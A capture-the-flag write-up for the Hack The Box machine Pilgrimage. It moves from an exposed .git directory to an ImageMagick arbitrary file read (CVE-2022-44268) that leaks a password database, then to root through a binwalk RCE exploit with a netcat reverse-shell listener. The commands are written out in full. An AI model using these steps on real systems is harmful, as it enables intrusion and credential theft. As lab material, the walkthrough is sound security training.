# Pilgrimage

> 🌐 **Web version (formatted with diagrams):** [imagitech.online/writeups/hackthebox/pilgrimage](https://imagitech.online/writeups/hackthebox/pilgrimage)

[Machine link](https://app.hackthebox.com/machines/Pilgrimage)

---

## Machine Information

| | |
|---|---|
| **Name** | Pilgrimage |
| **Platform** | Hack The Box |
| **Difficulty** | Medium |
| **OS** | Linux (Debian 5.10) |
| **Attack vector** | Exposed `.git`, CVE-2022-44268 arbitrary file read, CVE-2022-4510 binwalk RCE |

---

## Task 1: nginx version

```bash
nmap -sC -sV 10.129.94.30
```

![Nmap scan showing nginx 1.18.0 on port 80](../../../screenshots/pilgrimage-nmap.png)

```text
22/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1
80/tcp open  http    nginx 1.18.0
```

**Answer:** `1.18.0`

---

## Task 2: Exposed version-control directory

Entering the IP address in the browser returned no page, only the domain `pilgrimage.htb`:

![Browser error for pilgrimage.htb before the hosts entry](../../../screenshots/pilgrimage-domain-error.png)

I added it to `/etc/hosts`:

```text
10.129.94.30 pilgrimage.htb
```

After that, the site displayed the image-shrinking application:

![Pilgrimage home page](../../../screenshots/pilgrimage-homepage.png)

Directory enumeration on the domain found Git:

```bash
ffuf -u http://pilgrimage.htb/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt
```

```text
.git                    [Status: 301, Size: 169, Words: 5, Lines: 8]
.git/config             [Status: 200, Size: 92, Words: 9, Lines: 6]
.git/index              [Status: 200, Size: 3768, Words: 22, Lines: 16]
.git/HEAD               [Status: 200, Size: 23, Words: 2, Lines: 2]
```

**Answer:** `.git`

---

## Task 3: ImageMagick version

Download [git-dumper](https://github.com/arthaud/git-dumper) and dump the exposed repository:

```bash
python3 -m venv .venv
source .venv/bin/activate
pip install git-dumper
mkdir dump
git-dumper http://pilgrimage.htb/.git dump/
```

![Files in the dumped git repository](../../../screenshots/pilgrimage-git-dump.png)

The interesting file is `magick`. Check what it is and run it:

```bash
file magick
# magick: ELF 64-bit LSB executable, x86-64, ... stripped

./magick --version
# Version: ImageMagick 7.1.0-49 beta Q16-HDRI x86_64 ...
```

**Answer:** `7.1.0-49`

---

## Task 4: The 2022 file-read CVE

Using searchsploit:

```bash
searchsploit --json ImageMagick 7.1.0-49 | jq -r '.RESULTS_EXPLOIT[] | "\(.Title) -> \(.Codes)"'
```

```text
ImageMagick 7.1.0-49 - Arbitrary File Read -> CVE-2022-44268
ImageMagick 7.1.0-49 - DoS -> CVE-2022-44267
```

**Answer:** `CVE-2022-44268`

---

## Task 5: Where the application stores data

From `login.php` in the dumped repository we can tell it uses SQLite and that the database path is `/var/db/pilgrimage`:

![login.php source showing the SQLite connection string](../../../screenshots/pilgrimage-login-source.png)

```php
$db = new PDO('sqlite:/var/db/pilgrimage');
```

**Answer:** `/var/db/pilgrimage`

---

## Task 6: Emily's password

Use the [CVE-2022-44268 proof of concept](https://github.com/duc-nt/CVE-2022-44268-ImageMagick-Arbitrary-File-Read-PoC):

```bash
sudo apt install pngcrush imagemagick exiftool exiv2 -y
pngcrush -text a "profile" "/etc/passwd" sample.png
```

Upload `pngout.png` to Pilgrimage to be shrunk and download the result:

![Uploaded image and the shrunk file link](../../../screenshots/pilgrimage-uploaded-png.png)

```bash
wget http://pilgrimage.htb/shrunk/6b0d7c3142d06.png
identify -verbose 6b0d7c3142d06.png
```

Copy the hex string between "Raw profile type" and "signature" into a file, then reverse it with `xxd`:

![Decoded /etc/passwd from the PNG metadata](../../../screenshots/pilgrimage-passwd-read.png)

It worked. Repeat the process against `/var/db/pilgrimage`:

```bash
pngcrush -text a "profile" "/var/db/pilgrimage" sample.png
```

Upload and download again, save the much longer hex string to a text file and rebuild the database:

```bash
cat pilgrimage.txt | xxd -r -p > pilgrimage.db
sqlite3 pilgrimage.db
.dump
```

![SQLite dump containing Emily's password](../../../screenshots/pilgrimage-db-dump.png)

```text
INSERT INTO users VALUES('emily','abig…i123');
```

SSH in with that password.

**Answer:** `abig…i123`

---

## User Flag

```text
emily@pilgrimage:~$ ls
user.txt
emily@pilgrimage:~$ cat user.txt
f85e…f337
```

---

## Task 8: The root bash script

```bash
ps -aux | grep bash
```

![Process list showing /usr/sbin/malwarescan.sh running as root](../../../screenshots/pilgrimage-malwarescan.png)

```text
root  708  0.0  0.0   6816  2960 ?  Ss  Nov30  0:00 /bin/bash /usr/sbin/malwarescan.sh
root  739  0.0  0.0   6816  2312 ?  S   Nov30  0:00 /bin/bash /usr/sbin/malwarescan.sh
```

**Answer:** `/usr/sbin/malwarescan.sh`

---

## Task 9: The monitored directory

```bash
ps -aux | grep inotifywait
```

```text
root  737  0.0  0.0   2516   712 ?  S  Nov30  0:00 /usr/bin/inotifywait -m -e create /var/www/pilgrimage.htb/shrunk/
```

**Answer:** `/var/www/pilgrimage.htb/shrunk/`

---

## Task 10: The binwalk RCE CVE

```bash
binwalk
# Binwalk v2.3.2, Craig Heffner, ReFirmLabs

searchsploit --json Binwalk v2.3.2 | jq -r '.RESULTS_EXPLOIT[] | "\(.Title) -> \(.Codes)"'
# Binwalk v2.3.2 - Remote Command Execution (RCE) -> CVE-2022-4510
```

**Answer:** `CVE-2022-4510`

---

## Root Flag

Copy the exploit and generate a crafted PNG:

```bash
searchsploit -m 51249
python3 51249.py sample.png 10.10.14.173 4444
```

Set up a Python HTTP server and a netcat listener, then upload the generated `binwalk_exploit.png` into the monitored directory:

```bash
python3 -m http.server
nc -lvnp 4444
```

```bash
emily@pilgrimage:~$ cd /var/www/pilgrimage.htb/shrunk
emily@pilgrimage:/var/www/pilgrimage.htb/shrunk$ wget http://10.10.14.173:8000/binwalk_exploit.png
```

The root cron passes the new file to binwalk, which executes the embedded command. The listener receives a connection:

```text
Connection received on 10.129.94.30 38690
ls
_binwalk_exploit.png.extracted
pwd
/root/quarantine
cd /root
cat root.txt
a131…c7c5
```

![You have solved Pilgrimage](../../../screenshots/pilgrimage-solved.png)
